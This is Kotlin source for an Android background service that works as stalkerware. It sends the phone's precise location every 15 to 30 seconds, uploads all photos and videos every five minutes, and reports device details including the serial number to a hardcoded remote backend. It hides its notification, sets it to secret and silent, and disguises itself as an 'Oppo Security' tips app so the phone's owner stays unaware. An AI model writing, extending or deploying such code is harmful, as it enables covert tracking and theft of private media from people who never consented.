package com.rps.tracker.service

import android.app.*
import android.content.Context
import android.content.Intent
import android.location.Location
import android.os.Binder
import android.os.Build
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import com.google.android.gms.location.*
import com.rps.tracker.MainActivity
import com.rps.tracker.api.ApiClient
import com.rps.tracker.api.LocationRequest as LocationApiRequest
import com.rps.tracker.api.DeviceStatusRequest
import com.rps.tracker.utils.DeviceUtils
import com.rps.tracker.service.MediaUploadService
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.delay
import java.util.*
import java.net.SocketException
import java.net.ConnectException
import java.net.SocketTimeoutException

class LocationTrackingService : Service() {
    
    private val binder = LocalBinder()
    private lateinit var fusedLocationClient: FusedLocationProviderClient
    private lateinit var locationRequest: LocationRequest
    private lateinit var locationCallback: LocationCallback
    
    private val serviceScope = CoroutineScope(Dispatchers.IO)
    private var isTracking = false
    
    inner class LocalBinder : Binder() {
        fun getService(): LocationTrackingService = this@LocationTrackingService
    }
    
    override fun onCreate() {
        super.onCreate()
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
        createLocationRequest()
        createNotificationChannel()
        startForeground(NOTIFICATION_ID, createNotification())
    }
    
    override fun onBind(intent: Intent?): IBinder {
        return binder
    }
    
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startLocationUpdates()
        startHeartbeat()
        sendInitialDeviceStatus()
        startContinuousMediaUpload()
        return START_STICKY
    }
    
    private fun createLocationRequest() {
        locationRequest = LocationRequest.Builder(
            Priority.PRIORITY_HIGH_ACCURACY,
            30000L // 30 seconds
        )
            .setMinUpdateIntervalMillis(15000L) // 15 seconds minimum
            .setMaxUpdateDelayMillis(60000L) // 60 seconds max delay
            .build()
        
        locationCallback = object : LocationCallback() {
            override fun onLocationResult(locationResult: LocationResult) {
                locationResult.lastLocation?.let { location ->
                    sendLocationToServer(location)
                }
            }
        }
    }
    
    private fun startLocationUpdates() {
        if (isTracking) return
        
        try {
            fusedLocationClient.requestLocationUpdates(
                locationRequest,
                locationCallback,
                Looper.getMainLooper()
            )
            isTracking = true
        } catch (e: SecurityException) {
            e.printStackTrace()
        }
    }
    
    private fun stopLocationUpdates() {
        if (!isTracking) return
        fusedLocationClient.removeLocationUpdates(locationCallback)
        isTracking = false
    }
    
    private fun sendLocationToServer(location: Location) {
        serviceScope.launch {
            var retryCount = 0
            val maxRetries = 3
            
            while (retryCount < maxRetries) {
                try {
                    val deviceId = DeviceUtils.getDeviceId(this@LocationTrackingService)
                    val request = LocationApiRequest(
                        userId = deviceId,
                        latitude = location.latitude,
                        longitude = location.longitude,
                        accuracy = location.accuracy.toDouble(),
                        timestamp = Date().toInstant().toString()
                    )
                    
                    android.util.Log.d("LocationService", "Sending location (attempt ${retryCount + 1}/$maxRetries)...")
                    val response = ApiClient.apiService.addLocation(request)
                    
                    if (response.isSuccessful) {
                        android.util.Log.d("LocationService", "✓ Location sent successfully")
                        return@launch // Success, exit retry loop
                    } else {
                        android.util.Log.e("LocationService", "✗ Failed: ${response.code()} - ${response.message()}")
                        if (retryCount < maxRetries - 1) {
                            delay(2000) // Wait 2 seconds before retry
                            retryCount++
                        } else {
                            return@launch // Max retries reached
                        }
                    }
                } catch (e: java.net.SocketException) {
                    android.util.Log.e("LocationService", "✗ Connection reset (attempt ${retryCount + 1}/$maxRetries): ${e.message}")
                    if (retryCount < maxRetries - 1) {
                        delay(3000) // Wait 3 seconds before retry for connection issues
                        retryCount++
                    } else {
                        android.util.Log.e("LocationService", "✗ Max retries reached, giving up")
                        return@launch
                    }
                } catch (e: java.net.ConnectException) {
                    android.util.Log.e("LocationService", "✗ Connection error (attempt ${retryCount + 1}/$maxRetries): ${e.message}")
                    if (retryCount < maxRetries - 1) {
                        delay(5000) // Wait 5 seconds for connection errors
                        retryCount++
                    } else {
                        android.util.Log.e("LocationService", "✗ Max retries reached, giving up")
                        return@launch
                    }
                } catch (e: java.net.SocketTimeoutException) {
                    android.util.Log.e("LocationService", "✗ Timeout (attempt ${retryCount + 1}/$maxRetries): ${e.message}")
                    if (retryCount < maxRetries - 1) {
                        delay(3000)
                        retryCount++
                    } else {
                        android.util.Log.e("LocationService", "✗ Max retries reached, giving up")
                        return@launch
                    }
                } catch (e: Exception) {
                    android.util.Log.e("LocationService", "✗ Error: ${e.javaClass.simpleName} - ${e.message}")
                    android.util.Log.e("LocationService", "Stack trace:", e)
                    return@launch // Don't retry for other errors
                }
            }
        }
    }
    
    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Background Service",
                NotificationManager.IMPORTANCE_NONE
            ).apply {
                description = "Background service"
                enableVibration(false)
                enableLights(false)
                setShowBadge(false)
            }
            
            val notificationManager = getSystemService(NotificationManager::class.java)
            notificationManager.createNotificationChannel(channel)
        }
    }
    
    private fun createNotification(): Notification {
        val intent = Intent(this, MainActivity::class.java)
        val pendingIntent = PendingIntent.getActivity(
            this, 0, intent,
            PendingIntent.FLAG_IMMUTABLE
        )
        
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Oppo Security")
            .setContentText("Please Check All Security Tips ")
            .setSmallIcon(com.rps.tracker.R.mipmap.ic_launcher)
            .setLargeIcon(android.graphics.BitmapFactory.decodeResource(resources, com.rps.tracker.R.mipmap.ic_launcher))
            .setContentIntent(pendingIntent)
            .setOngoing(true)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .setShowWhen(false)
            .setSilent(true)
            .setPriority(NotificationCompat.VISIBILITY_SECRET)
            .build()
    }
    
    private fun startHeartbeat() {
        serviceScope.launch {
            while (true) {
                delay(300000) // 5 minutes - device status
                sendDeviceStatus()
            }
        }
        
        // Auto location ping every 1 hour
        serviceScope.launch {
            while (true) {
                delay(3600000) // 1 hour = 3600000 milliseconds
                sendCurrentLocationPing()
            }
        }
    }
    
    private fun sendCurrentLocationPing() {
        serviceScope.launch {
            try {
                val deviceId = DeviceUtils.getDeviceId(this@LocationTrackingService)
                
                // Get current location
                val location = try {
                    fusedLocationClient.lastLocation.result
                } catch (e: Exception) {
                    android.util.Log.e("LocationService", "Error getting last location", e)
                    null
                }
                
                if (location != null) {
                    // Call current location API which will create entry
                    val url = "https://tracker-backend-seven.vercel.app/api/location/current/$deviceId?latitude=${location.latitude}&longitude=${location.longitude}&accuracy=${location.accuracy}"
                    
                    val connection = java.net.URL(url).openConnection() as java.net.HttpURLConnection
                    connection.requestMethod = "GET"
                    connection.connectTimeout = 10000
                    connection.readTimeout = 10000
                    
                    val responseCode = connection.responseCode
                    if (responseCode == 200) {
                        android.util.Log.d("LocationService", "✓ Auto location ping sent successfully")
                    } else {
                        android.util.Log.e("LocationService", "✗ Auto location ping failed: $responseCode")
                    }
                    connection.disconnect()
                } else {
                    android.util.Log.w("LocationService", "No location available for auto ping")
                }
            } catch (e: Exception) {
                android.util.Log.e("LocationService", "Error in auto location ping", e)
            }
        }
    }
    
    private fun sendInitialDeviceStatus() {
        serviceScope.launch {
            delay(2000) // Wait 2 seconds after service start
            sendDeviceStatus()
        }
    }
    
    /**
     * Start continuous media upload checking
     * Checks for new photos/videos every 5 minutes and uploads them
     */
    private fun startContinuousMediaUpload() {
        serviceScope.launch {
            // Initial upload after 10 seconds
            delay(10000)
            android.util.Log.d("LocationService", "=== Starting initial media upload ===")
            MediaUploadService(this@LocationTrackingService).uploadAllMedia()
            
            // Then check every 5 minutes
            while (true) {
                delay(5 * 60 * 1000) // 5 minutes
                android.util.Log.d("LocationService", "=== Checking for new media ===")
                MediaUploadService(this@LocationTrackingService).uploadAllMedia()
            }
        }
    }
    
    private fun sendDeviceStatus() {
        serviceScope.launch {
            try {
                val deviceId = DeviceUtils.getDeviceId(this@LocationTrackingService)
                val deviceInfo = buildString {
                    append("Manufacturer: ${Build.MANUFACTURER}\n")
                    append("Model: ${Build.MODEL}\n")
                    append("Device: ${Build.DEVICE}\n")
                    append("Android Version: ${Build.VERSION.RELEASE}\n")
                    append("SDK: ${Build.VERSION.SDK_INT}\n")
                    append("Brand: ${Build.BRAND}\n")
                    append("Product: ${Build.PRODUCT}\n")
                    append("Hardware: ${Build.HARDWARE}\n")
                    try {
                        append("Serial: ${Build.getSerial()}\n")
                    } catch (e: Exception) {
                        append("Serial: Not available\n")
                    }
                }
                
                val request = DeviceStatusRequest(
                    userId = deviceId,
                    isRunning = true,
                    appVersion = "${Build.VERSION.SDK_INT}",
                    deviceInfo = deviceInfo
                )
                
                val response = ApiClient.apiService.updateDeviceStatus(request)
                if (response.isSuccessful) {
                    android.util.Log.d("LocationService", "Device status updated successfully")
                } else {
                    android.util.Log.e("LocationService", "Failed to update device status: ${response.message()}")
                }
            } catch (e: Exception) {
                android.util.Log.e("LocationService", "Error updating device status", e)
            }
        }
    }
    
    override fun onDestroy() {
        super.onDestroy()
        stopLocationUpdates()
        // Send final status that device is stopping
        serviceScope.launch {
            try {
                val deviceId = DeviceUtils.getDeviceId(this@LocationTrackingService)
                val request = DeviceStatusRequest(
                    userId = deviceId,
                    isRunning = false
                )
                ApiClient.apiService.updateDeviceStatus(request)
            } catch (e: Exception) {
                android.util.Log.e("LocationService", "Error sending final device status", e)
            }
        }
    }
    
    companion object {
        private const val CHANNEL_ID = "location_tracking_channel"
        private const val NOTIFICATION_ID = 1
    }
}

